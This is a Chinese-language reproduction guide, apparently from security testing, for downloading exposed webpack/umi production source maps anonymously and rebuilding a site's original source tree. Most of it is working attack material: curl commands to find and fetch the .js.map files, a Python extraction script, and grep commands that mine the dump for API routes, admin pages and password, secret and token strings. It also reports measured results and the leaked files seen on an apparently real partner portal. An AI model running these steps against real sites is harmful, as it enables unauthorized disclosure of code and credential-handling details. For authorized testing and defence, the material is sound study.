# 复现：webpack/umi 生产 .js.map 匿名下载 → 原始源码树

## 0. 前置
零账号、零 Cookie、零 Authorization。仅需目标站点可达。
本机有系统代理/TUN 时必须 curl --noproxy '*' 或 requests trust_env=False（大文件经 mitm 代理常断流，会得出"404"假阴性）。

## 1. 找 bundle 名
curl -sk --noproxy '*' https://<HOST>/ -o index.html
grep -oE 'src="[^"]+\.js"' index.html | head -20
# umi 典型：/umi.<hash>.js
# 异步 chunk 映射模板一般在主包里：d.u=e=>"static/js/async/"+e+"."+{...}[e]+".js"
# umi 风格：/<8位id>-async.<hash>.js

## 2. 直接拉 map（判据：200 + octet-stream + 非空 sourcesContent）
curl -sk --noproxy '*' -o umi.map -w '%{http_code} %{size_download} %{content_type}\n' \
  https://<HOST>/umi.d292a1df.js.map
curl -sk --noproxy '*' -o c1.map -w '%{http_code} %{size_download}\n' \
  https://<HOST>/05793652-async.dee3c6fd.js.map

# 实测值（伙伴门户样例）：
#   umi.d292a1df.js.map            -> 200  6419532  application/octet-stream
#   /05793652-async.dee3c6fd.js.map-> 200  33967
#   /b7c61589-async.c677e211.js.map-> 200  96873

## 3. 还原源码树
python3 - <<'PY'
import json, os, sys, pathlib
m = json.load(open('umi.map'))
print('sources =', len(m['sources']), 'hasContent =', len(m.get('sourcesContent') or []))
out = pathlib.Path('src_dump')
n = 0
for s, c in zip(m['sources'], m.get('sourcesContent') or []):
    if c is None or '/node_modules/' in s:   # 只要自有代码
        continue
    p = out / s.lstrip('/').replace('webpack://','').lstrip('.')
    p.parent.mkdir(parents=True, exist_ok=True)
    p.write_text(c, encoding='utf-8', errors='ignore'); n += 1
print('extracted non-node_modules files =', n)   # 样例：154
PY

## 4. 榨取（拿到源码后先做这三件）
grep -rn "request(" src_dump/src/services | head -100        # 全部 API 路径与参数模型
grep -rn "path:" src_dump/src/pages -A2 | head -60           # 路由表 / 内部管理页
grep -rniE "password|secret|token|access" src_dump/src --include=*.ts --include=*.tsx | head -60

## 5. 观察到的泄露面（样例）
src/pages/user/login/index.tsx              登录逻辑、跳转 sink、验证码处理
src/pages/bd/permissions/index.tsx          BD 权限管理页
src/pages/system/user|role|menu/index.tsx   系统管理三件套
src/pages/log/*                             审计日志页
src/services/user/getUserInfo.ts            用户信息 API 契约
src/store/access-token.ts                   token 存取实现（存储位置/键名/是否加密）
User 模型字段                                 含 password / googleAuthKey 等字段名定义

## 6. 阴性对照与判据
- 200 + text/html 且内容是首页 → SPA fallback，不是真 map。
- 200 但 sourcesContent 为空/缺失 → 只有文件清单（sources 泄漏），价值降级但仍可用作路径枚举。
- 404 不代表"不存在"：块名带 contenthash，必须从当前主包重新推导；大 chunk 也要单独试。